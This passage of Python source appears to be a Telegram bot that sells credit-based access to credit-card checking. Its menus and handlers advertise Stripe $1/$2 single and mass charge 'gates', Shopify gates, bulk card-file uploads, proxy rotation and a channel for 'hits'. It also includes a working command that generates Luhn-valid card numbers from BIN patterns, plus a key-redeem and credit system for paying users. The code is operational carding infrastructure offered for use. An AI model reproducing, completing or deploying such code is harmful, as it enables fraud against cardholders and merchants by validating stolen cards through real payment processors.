                        f"〖 𝗦𝗘𝗧 𝗔𝗦 𝗦𝗜𝗧𝗘 〗\n━━━━━━━━━━━━━━━━━━\nCurrent: {current if current else 'Not Set'}\n\nUsage: <code>/setas [site_url]</code>")
        return

    site_url = " ".join(context.args)
    set_as_site(site_url)
    normalized = normalize_as_url(site_url)

    await safe_send(context, update.effective_chat.id,
                    f"✅ AS Site Updated!\n━━━━━━━━━━━━━━━━━━\n🔗 Site: {normalized}\n\nAll users will now use this site for /as checks")

# ============================================
# KEY COMMANDS
# ============================================
def format_keys_as_redeem(keys):
    """Format keys in `/redeem CJAY-XXXX-XXXX-XXXX` style, one per line."""
    return "\n".join(f"/redeem {k}" for k in keys)

async def genkey_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id

    if user_id != OWNER_ID:
        await safe_send(context, update.effective_chat.id, "🔒 Owner only command!")
        return

    key_code = create_key()

    text = f"""🔑 <b>𝗞𝗘𝗬 𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘𝗗</b>
━━━━━━━━━━━━━━━━━━
💎 Credits: {CREDITS_PER_KEY}
⏰ Expires: {KEY_EXPIRY_MINUTES} min
━━━━━━━━━━━━━━━━━━
<code>/redeem {key_code}</code>
━━━━━━━━━━━━━━━━━━
📋 Tap to copy"""

    await safe_send(context, update.effective_chat.id, text)

async def genmultikey_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id

    if user_id != OWNER_ID:
        await safe_send(context, update.effective_chat.id, "🔒 Owner only command!")
        return

    if not context.args:
        await safe_send(context, update.effective_chat.id, "Usage: <code>/genmultikey [count]</code>\nExample: <code>/genmultikey 10</code>")
        return

    try:
        count = int(context.args[0])
        if count < 1 or count > 50:
            await safe_send(context, update.effective_chat.id, "Count must be 1-50!")
            return
    except:
        await safe_send(context, update.effective_chat.id, "Invalid count!")
        return

    keys = [create_key() for _ in range(count)]
    keys_text = format_keys_as_redeem(keys)

    text = f"""🔑 <b>𝗠𝗨𝗟𝗧𝗜 𝗞𝗘𝗬𝗦 𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘𝗗</b>
━━━━━━━━━━━━━━━━━━
📦 Count: {count}
💎 Credits per key: {CREDITS_PER_KEY}
⏰ Expires: {KEY_EXPIRY_MINUTES} min
━━━━━━━━━━━━━━━━━━

<code>{keys_text}</code>

━━━━━━━━━━━━━━━━━━
📋 Tap a line to copy"""

    await safe_send(context, update.effective_chat.id, text)

# ============================================
# REDEEM & CREDITS
# ============================================
async def redeem_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    cache_user_info(update.effective_user)

    if not context.args:
        await safe_send(context, update.effective_chat.id, "〖 𝗥𝗘𝗗𝗘𝗘𝗠 〗\n━━━━━━━━━━━━━━━━━━\n<code>/redeem [key]</code>")
        return

    key_code = " ".join(context.args)
    success, message, credits = redeem_key(key_code, user_id)

    if success:
        text = f"""✅ <b>𝗞𝗘𝗬 𝗥𝗘𝗗𝗘𝗘𝗠𝗘𝗗</b>
━━━━━━━━━━━━━━━━━━
💎 Credits Added: {CREDITS_PER_KEY}
💰 Total Credits: {credits}
━━━━━━━━━━━━━━━━━━"""
    else:
        text = f"""❌ <b>𝗥𝗘𝗗𝗘𝗘𝗠 𝗙𝗔𝗜𝗟𝗘𝗗</b>
━━━━━━━━━━━━━━━━━━
{message}
━━━━━━━━━━━━━━━━━━"""

    await safe_send(context, update.effective_chat.id, text)

async def credits_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    cache_user_info(update.effective_user)
    text = format_credit_info(user_id)
    await safe_send(context, update.effective_chat.id, text)

# ============================================
# TOOL COMMANDS
# ============================================
async def chkbin_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await safe_send(context, update.effective_chat.id, "🔍 <code>/chkbin [6 digit bin]</code>\nExample: <code>/chkbin 453201</code>")
        return

    bin_input = "".join(c for c in context.args[0] if c.isdigit())[:6]
    if len(bin_input) < 6:
        await safe_send(context, update.effective_chat.id, "❌ Invalid BIN! Need 6 digits")
        return

    bin_data = get_bin_info(bin_input)
    text = f"""🔍 <b>𝗕𝗜𝗡 𝗟𝗢𝗢𝗞𝗨𝗣</b>
━━━━━━━━━━━━━━━━━━
🔢 BIN: <code>{bin_input}</code>
💳 Brand: {bin_data['brand'].upper()}
📊 Type: {bin_data['card_type'].upper()}
📈 Level: {bin_data['level'].upper()}
🏦 Bank: {bin_data['bank'].upper()}
🌍 Country: {bin_data['country_name'].upper()} {bin_data['country_flag']}
━━━━━━━━━━━━━━━━━━"""

    await safe_send(context, update.effective_chat.id, text)

async def gen_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args or len(context.args) < 2:
        await safe_send(context, update.effective_chat.id, "💳 <code>/gen [pattern] [count]</code>\nExample: <code>/gen 528497xxxx|06|28|xxx 5</code>")
        return

    bin_input = context.args[0]
    try:
        count = int(context.args[1])
        if count < 1 or count > 100:
            await safe_send(context, update.effective_chat.id, "Count must be 1-100!")
            return
    except:
        await safe_send(context, update.effective_chat.id, "Invalid count!")
        return

    cards = generate_cards_from_bin(bin_input, count)

    if not cards:
        await safe_send(context, update.effective_chat.id, "❌ Invalid pattern!")
        return

    text = f"💳 <b>GENERATED CARDS</b>\n━━━━━━━━━━━━━━━━━━━\n📦 Pattern: <code>{bin_input}</code>\n📊 Count: {len(cards)}\n🔒 Luhn: Valid\n━━━━━━━━━━━━━━━━━━━\n\n<code>{chr(10).join(cards)}</code>\n━━━━━━━━━━━━━━━━━━━\n📋 Tap to copy"
    await safe_send(context, update.effective_chat.id, text)

# ============================================
# PROXY COMMANDS
# ============================================
async def setpx_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id

    if not context.args:
        await safe_send(context, update.effective_chat.id, "〖 𝗦𝗘𝗧 𝗣𝗥𝗢𝗫𝗬 〗\n━━━━━━━━━━━━━━━━━━\n<code>/setpx [proxy]</code>\nFormat: <code>host:port:user:pass</code>\nMultiple: <code>/setpx p1, p2</code>")
        return

    proxy_input = " ".join(context.args)
    proxies = [p.strip() for p in proxy_input.split(",") if p.strip()]

    user_proxies[user_id] = proxies
    user_current_proxy[user_id] = proxies[0]
    user_proxy_enabled[user_id] = True
    save_data()

    await safe_send(context, update.effective_chat.id,
                    f"✅ <b>𝗣𝗥𝗢𝗫𝗜𝗘𝗦 𝗦𝗘𝗧</b>\n━━━━━━━━━━━━━━━━━━\n📊 Count: {len(proxies)}\n🌐 Status: ON\n━━━━━━━━━━━━━━━━━━")

async def listpx_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    proxies = user_proxies.get(user_id, [])

    if not proxies:
        await safe_send(context, update.effective_chat.id, "❌ No proxies set!")
        return

    text = f"📋 <b>𝗣𝗥𝗢𝗫𝗜𝗘𝗦</b>\n━━━━━━━━━━━━━━━━━━\n📊 Total: {len(proxies)}\n🌐 Status: {get_proxy_status_text(user_id)}\n━━━━━━━━━━━━━━━━━━\n\n"
    for i, px in enumerate(proxies, 1):
        text += f"{i}. <code>{px}</code>\n"

    await safe_send(context, update.effective_chat.id, text)

async def clearpx_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user_proxies[user_id] = []
    user_current_proxy[user_id] = None
    user_proxy_enabled[user_id] = False
    save_data()
    await safe_send(context, update.effective_chat.id, "✅ Proxies cleared!")

# ============================================
# SITES COMMANDS
# ============================================
async def setsites_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    set_user_state(user_id, {"action": "waiting_sites"})
    await safe_send(context, update.effective_chat.id, "📂 Send sites (one per line or comma separated)")

async def process_sites_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    state = get_user_state(user_id)

    if not state or state.get("action") != "waiting_sites":
        return

    clear_user_state(user_id)
    text = update.message.text
    sites = [s.strip() for s in text.replace(",", "\n").split("\n") if s.strip()]
    normalized = []
    for site in sites:
        if not site.startswith(('http://', 'https://')):
            site = 'https://' + site
        normalized.append(site.rstrip('/'))

    user_sites[user_id] = normalized
    user_site_index[user_id] = 0
    save_data()
    await safe_send(context, update.effective_chat.id, f"✅ {len(normalized)} sites added!")

async def listsites_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    sites = user_sites.get(user_id, [])

    if not sites:
        await safe_send(context, update.effective_chat.id, "❌ No sites set!")
        return

    text = f"📋 <b>𝗦𝗜𝗧𝗘𝗦</b>\n━━━━━━━━━━━━━━━━━━\n📊 Total: {len(sites)}\n━━━━━━━━━━━━━━━━━━\n\n"
    for i, site in enumerate(sites, 1):
        text += f"{i}. <code>{site}</code>\n"

    await safe_send(context, update.effective_chat.id, text)

async def clearsites_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user_sites[user_id] = []
    user_site_index[user_id] = 0
    save_data()
    await safe_send(context, update.effective_chat.id, "✅ Sites cleared!")

# ============================================
# ADMIN CREDIT COMMANDS
# ============================================
async def addcredit_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != OWNER_ID:
        await safe_send(context, update.effective_chat.id, "🔒 Owner only!")
        return

    if not context.args or len(context.args) < 2:
        await safe_send(context, update.effective_chat.id, "<code>/addcredit [user_id] [amount]</code>")
        return

    try:
        target_id = int(context.args[0])
        amount = int(context.args[1])
    except:
        await safe_send(context, update.effective_chat.id, "Invalid input!")
        return

    if target_id not in user_credits:
        user_credits[target_id] = 0
    user_credits[target_id] += amount
    save_data()
    await safe_send(context, update.effective_chat.id, f"✅ Added {amount} credits to {target_id}\nTotal: {user_credits[target_id]}")

async def setcredit_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != OWNER_ID:
        await safe_send(context, update.effective_chat.id, "🔒 Owner only!")
        return

    if not context.args or len(context.args) < 2:
        await safe_send(context, update.effective_chat.id, "<code>/setcredit [user_id] [amount]</code>")
        return

    try:
        target_id = int(context.args[0])
        amount = int(context.args[1])
    except:
        await safe_send(context, update.effective_chat.id, "Invalid input!")
        return

    user_credits[target_id] = amount
    save_data()
    await safe_send(context, update.effective_chat.id, f"✅ Set {target_id} credits to {amount}")

async def delcredit_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != OWNER_ID:
        await safe_send(context, update.effective_chat.id, "🔒 Owner only!")
        return

    if not context.args:
        await safe_send(context, update.effective_chat.id, "<code>/delcredit [user_id]</code>")
        return

    try:
        target_id = int(context.args[0])
    except:
        await safe_send(context, update.effective_chat.id, "Invalid input!")
        return

    user_credits.pop(target_id, None)
    save_data()
    await safe_send(context, update.effective_chat.id, f"✅ Removed {target_id} from database")

# ============================================
# USERS LIST
# ============================================
def format_all_users_text(page=1, per_page=10):
    users = [{"user_id": OWNER_ID, "credits": "∞ (ØWNΞR)", "is_owner": True}]
    for uid, credits in user_credits.items():
        if uid != OWNER_ID:
            users.append({"user_id": uid, "credits": credits, "is_owner": False})

    total_users = len(users)
    total_pages = max(1, (total_users + per_page - 1) // per_page)
    page = max(1, min(page, total_pages))
    start_idx = (page - 1) * per_page
    page_users = users[start_idx:start_idx + per_page]

    text = f"📊 <b>ALL USERS</b>\n━━━━━━━━━━━━━━━━━━━\n📖 Page: {page}/{total_pages}\n👥 Total: {total_users}\n━━━━━━━━━━━━━━━━━━━\n\n"
    for i, user in enumerate(page_users, start=start_idx + 1):
        tag = " 👑" if user["is_owner"] else ""
        handle = get_user_display(user['user_id'])
        text += f"#{i}\n├ {handle}\n├ ID: <code>{user['user_id']}</code>\n├ Credits: {user['credits']}{tag}\n━━━━━━━━━━━━━━━━━━━\n\n"
    return text, page, total_pages

# ============================================
# CALLBACK HANDLER
# ============================================
async def callback_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    user_id = query.from_user.id
    cache_user_info(query.from_user)
    data = query.data

    await query.answer()

    if data == "no_action":
        return

    if data.startswith("stop_"):
        check_type = data.replace("stop_", "")
        set_stop_flag(user_id, True, check_type)
        return

    back_markup = InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Back", callback_data="back_main")]])

    if data == "gate_as":
        await safe_edit(query.message, get_gate_info(), reply_markup=back_markup)
    elif data == "gate_charge":
        await safe_edit(query.message, f"""💰 <b>𝗦𝗧𝗥𝗜𝗣𝗘 𝗖𝗛𝗔𝗥𝗚𝗘</b>
━━━━━━━━━━━━━━━━━━━━━━━
💸 Cost: {SC_CREDIT_COST} Credits per Request
👑 Access: VIP Exclusive

[⚡ Gateway] Stripe Charge • $1 Mode
• <code>/sc</code> → $1 • Single Charge
• <code>/sd</code> → $2 • Single Charge

[🚀 Gateway] Stripe Mass • Mass Mode
• <code>/msc</code> → $1 • Mass Charge
• <code>/msd</code> → $2 • Mass Charge
━━━━━━━━━━━━━━━━━━━━━━━
📡 Status: 🟢 ONLINE • STABLE
━━━━━━━━━━━━━━━━━━━━━━━""", reply_markup=back_markup)
    elif data == "gate_shopify":
        await safe_edit(query.message, f"""🛒 <b>𝗦𝗛𝗢𝗣𝗜𝗙𝗬 𝗚𝗔𝗧𝗘𝗪𝗔𝗬</b>
━━━━━━━━━━━━━━━━━━━━━━━
💸 Cost: {CREDIT_COST_PER_CHECK} Credits per Request
👑 Access: VIP Exclusive

[⚡ Gateway] Shopify • Smart Mode
• <code>/sh</code> → Single Check
• <code>/msh</code> → Mass Check

[🛠 Tools] Shopify Config
• <code>/setpx</code> → Set Proxy
• <code>/setsites</code> → Set Sites
━━━━━━━━━━━━━━━━━━━━━━━
📡 Status: 🟢 ONLINE • STABLE
━━━━━━━━━━━━━━━━━━━━━━━""", reply_markup=back_markup)
    elif data == "tool_menu":
        keyboard = [
            [InlineKeyboardButton("🔍 Check BIN", callback_data="tool_chkbin"),
             InlineKeyboardButton("💳 Gen Cards", callback_data="tool_gen")],
            [InlineKeyboardButton("◀️ Back", callback_data="back_main")]
        ]
        await safe_edit(query.message, "🛠 <b>TOOL MENU</b>\n━━━━━━━━━━━━━━━━━━━", InlineKeyboardMarkup(keyboard))
    elif data == "tool_chkbin":
        await safe_edit(query.message, "🔍 <code>/chkbin [6 digit bin]</code>", reply_markup=back_markup)
    elif data == "tool_gen":
        await safe_edit(query.message, "💳 <code>/gen [pattern] [count]</code>", reply_markup=back_markup)
    elif data == "credit_info":
        await safe_edit(query.message, format_credit_info(user_id), reply_markup=back_markup)
    elif data == "admin_panel" and user_id == OWNER_ID:
        keyboard = [
            [InlineKeyboardButton("🔑 Gen Key", callback_data="admin_genkey"),
             InlineKeyboardButton("🔑 Multi Key", callback_data="admin_genmulti")],
            [InlineKeyboardButton("🔗 Set AS Site", callback_data="admin_setas"),
             InlineKeyboardButton("👥 Users", callback_data="admin_users")],
            [InlineKeyboardButton("◀️ Back", callback_data="back_main")]
        ]
        await safe_edit(query.message, "🔒 <b>ADMIN PANEL</b>\n━━━━━━━━━━━━━━━━━━━", InlineKeyboardMarkup(keyboard))
    elif data == "admin_genkey" and user_id == OWNER_ID:
        key_code = create_key()
        await safe_edit(query.message, f"🔑 <b>𝗞𝗘𝗬</b>\n━━━━━━━━━━━━━━━━━━\n<code>/redeem {key_code}</code>\n━━━━━━━━━━━━━━━━━━\n📋 Tap to copy", reply_markup=back_markup)
    elif data == "admin_genmulti" and user_id == OWNER_ID:
        set_user_state(user_id, {"action": "waiting_multikey_count", "msg": query.message})
        await safe_edit(query.message, "📋 Send count (1-50):", reply_markup=back_markup)
    elif data == "admin_setas" and user_id == OWNER_ID:
        current = get_as_site()
        await safe_edit(query.message, f"🔗 <b>𝗦𝗘𝗧 𝗔𝗦 𝗦𝗜𝗧𝗘</b>\n━━━━━━━━━━━━━━━━━━\nCurrent: {current if current else 'Not Set'}\n\nSend new site URL:", reply_markup=back_markup)
        set_user_state(user_id, {"action": "waiting_as_site", "msg": query.message})
    elif data == "admin_users" and user_id == OWNER_ID:
        text, page, total = format_all_users_text(1)
        keyboard = [
            [InlineKeyboardButton("◀️ Prev", callback_data="users_prev_1"),
             InlineKeyboardButton("▶️ Next", callback_data="users_next_1")],
            [InlineKeyboardButton("◀️ Back", callback_data="admin_panel")]
        ]
        await safe_edit(query.message, text, InlineKeyboardMarkup(keyboard))
    elif data.startswith("users_prev_"):
        page = int(data.split("_")[2]) - 1
        text, np, total = format_all_users_text(page)
        keyboard = [[InlineKeyboardButton("◀️ Prev", callback_data=f"users_prev_{np}"), InlineKeyboardButton("▶️ Next", callback_data=f"users_next_{np}")], [InlineKeyboardButton("◀️ Back", callback_data="admin_panel")]]
        await safe_edit(query.message, text, InlineKeyboardMarkup(keyboard))
    elif data.startswith("users_next_"):
        page = int(data.split("_")[2]) + 1
        text, np, total = format_all_users_text(page)
        keyboard = [[InlineKeyboardButton("◀️ Prev", callback_data=f"users_prev_{np}"), InlineKeyboardButton("▶️ Next", callback_data=f"users_next_{np}")], [InlineKeyboardButton("◀️ Back", callback_data="admin_panel")]]
        await safe_edit(query.message, text, InlineKeyboardMarkup(keyboard))
    elif data == "back_main":
        keyboard = [
            [InlineKeyboardButton("💳 Auto Stripe", callback_data="gate_as"),
             InlineKeyboardButton("💰 Charge Gate", callback_data="gate_charge")],
            [InlineKeyboardButton("🛒 Shopify Gate", callback_data="gate_shopify"),
             InlineKeyboardButton("🛠 Tools", callback_data="tool_menu")],
            [InlineKeyboardButton("💎 Credits", callback_data="credit_info")]
        ]
        if user_id == OWNER_ID:
            keyboard.append([InlineKeyboardButton("🔒 Admin Panel", callback_data="admin_panel")])
        await safe_edit(query.message, WELCOME_MESSAGE, InlineKeyboardMarkup(keyboard))

# ============================================
# MESSAGE HANDLER
# ============================================
async def message_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.message:
        return
    user_id = update.effective_user.id
    cache_user_info(update.effective_user)
    state = get_user_state(user_id)

    # Handle Feedback Photo Uploads
    if update.message.photo and state and state.get("action") == "waiting_feedback":
        photo_id = update.message.photo[-1].file_id
        text_caption = update.message.caption if update.message.caption else ""
        caption = f"📸 <b>𝗙𝗘𝗘𝗗𝗕𝗔𝗖𝗞 𝗦𝗨𝗕𝗠𝗜𝗧𝗧𝗘𝗗</b>\n━━━━━━━━━━━━━━━━━━\n👤 User: {get_user_display(user_id)}\n🆔 ID: <code>{user_id}</code>\n💬 Note: {text_caption}"

        try:
            await context.bot.send_photo(chat_id=FEEDBACK_CHANNEL, photo=photo_id, caption=caption, parse_mode="HTML")
            await safe_send(context, update.effective_chat.id, "✅ Feedback sent successfully!")
        except Exception:
            await safe_send(context, update.effective_chat.id, f"❌ Failed to send feedback. Make sure bot is admin in {FEEDBACK_CHANNEL}.")
        clear_user_state(user_id)
        return

    # Handle document uploads for mass checks
    if update.message.document and state:
        action = state.get("action")
        if action == "waiting_astxt":
            await process_astxt_file(update, context)
            return
        elif action in ["waiting_msctxt", "waiting_msdtxt", "waiting_mshtxt"]:
            await process_mass_file(update, context, action)
            return

    if update.message.text:
        if state and state.get("action") == "waiting_sites":
            await process_sites_input(update, context)
            return

        if state and state.get("action") == "waiting_multikey_count":
            try:
                count = int(update.message.text)
                if 1 <= count <= 50:
                    keys = [create_key() for _ in range(count)]
                    keys_text = format_keys_as_redeem(keys)
                    msg = state.get("msg")
                    if msg:
                        await safe_edit(msg, f"🔑 <b>𝗠𝗨𝗟𝗧𝗜 𝗞𝗘𝗬𝗦</b>\n━━━━━━━━━━━━━━━━━━\n📦 Count: {count}\n━━━━━━━━━━━━━━━━━━\n\n<code>{keys_text}</code>\n━━━━━━━━━━━━━━━━━━\n📋 Tap a line to copy")
            except:
                pass
            finally:
                clear_user_state(user_id)
            return

        if state and state.get("action") == "waiting_as_site":
            site_url = update.message.text.strip()
            set_as_site(site_url)
            normalized = normalize_as_url(site_url)
            msg = state.get("msg")
            if msg:
                await safe_edit(msg, f"✅ <b>𝗔𝗦 𝗦𝗜𝗧𝗘 𝗨𝗣𝗗𝗔𝗧𝗘𝗗</b>\n━━━━━━━━━━━━━━━━━━\n🔗 {normalized}\n━━━━━━━━━━━━━━━━━━")
            clear_user_state(user_id)
            return

# ============================================
# MAIN
# ============================================
def main():
    load_data()

    app = Application.builder().token(BOT_TOKEN).concurrent_updates(True).build()

    # Core
    app.add_handler(CommandHandler("start", start_command))
    app.add_handler(CommandHandler("help", help_command))
    app.add_handler(CommandHandler("fl", fl_command))

    # Gateway Checkers
    app.add_handler(CommandHandler("as", as_single_command))
    app.add_handler(CommandHandler("astxt", as_mass_txt_command))
    app.add_handler(CommandHandler("sc", sc_single_command))
    app.add_handler(CommandHandler("msc", msc_command))
    app.add_handler(CommandHandler("sd", sd_single_command))
    app.add_handler(CommandHandler("msd", msd_command))
    app.add_handler(CommandHandler("sh", sh_single_command))
    app.add_handler(CommandHandler("msh", msh_command))

    # Admin & Tools
    app.add_handler(CommandHandler("setas", setas_command))
    app.add_handler(CommandHandler("genkey", genkey_command))
    app.add_handler(CommandHandler("genmultikey", genmultikey_command))
    app.add_handler(CommandHandler("redeem", redeem_command))
    app.add_handler(CommandHandler("credits", credits_command))
    app.add_handler(CommandHandler("chkbin", chkbin_command))
    app.add_handler(CommandHandler("gen", gen_command))
    app.add_handler(CommandHandler("setpx", setpx_command))
    app.add_handler(CommandHandler("listpx", listpx_command))
    app.add_handler(CommandHandler("clearpx", clearpx_command))
    app.add_handler(CommandHandler("setsites", setsites_command))
    app.add_handler(CommandHandler("listsites", listsites_command))
    app.add_handler(CommandHandler("clearsites", clearsites_command))
    app.add_handler(CommandHandler("addcredit", addcredit_command))
    app.add_handler(CommandHandler("setcredit", setcredit_command))
    app.add_handler(CommandHandler("delcredit", delcredit_command))

    app.add_handler(CallbackQueryHandler(callback_handler))
    app.add_handler(MessageHandler(filters.ALL & ~filters.COMMAND, message_handler))

    async def error_handler(update, context):
        error = context.error
        if "Conflict" in str(error) or "Message is not modified" in str(error):
            return
        print(f"⚠️ Error: {str(error)[:150]}")

    app.add_error_handler(error_handler)

    print(f"🤖 {BOT_BRAND} Bot Started!")
    print(f"🔑 Owner: {OWNER_ID}")
    print(f"📢 Hits Channel: {CHARGE_CHANNEL}")
    print(f"📸 Feedback Channel: {FEEDBACK_CHANNEL}")
    print(f"🔗 AS Site: {get_as_site() or 'Not Set'}")
    print(f"📦 as.py loaded: {AS_IMPORTED}")
    print(f"⚡ Mass concurrency: {MASS_CONCURRENCY}")

    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
